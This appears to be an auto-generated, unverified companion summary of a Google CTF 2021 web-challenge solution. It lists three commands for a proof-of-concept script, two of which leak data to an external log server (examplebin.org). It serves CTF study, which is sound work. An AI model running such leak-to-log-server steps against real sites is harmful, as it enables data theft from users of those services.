# Solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-97AFEE1CD9A807F6`
> Repository: google/google-ctf
> Original path: 2021/quals/web-security-driven/solution/README.md
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2021/quals/web-security-driven/solution/README.md
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2021
**Difficulty:** 

## Description

Public 2021 write-up for Solver.

## Concept

Reproduce the documented solution for Solver and recover the flag.

## Objective

Reproduce the documented solution for Solver and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
python3 solution/poc.py --reset --prefix acc3214_
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
python3 solution/poc.py --leak-domain --log-server 'https://examplebin.org'
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
python3 solution/poc.py --log-server 'https://examplebin.org' --send --domain doc-12-73561
```

## Source

- Repository: `google/google-ctf`
- Path: `2021/quals/web-security-driven/solution/README.md`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2021/quals/web-security-driven/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
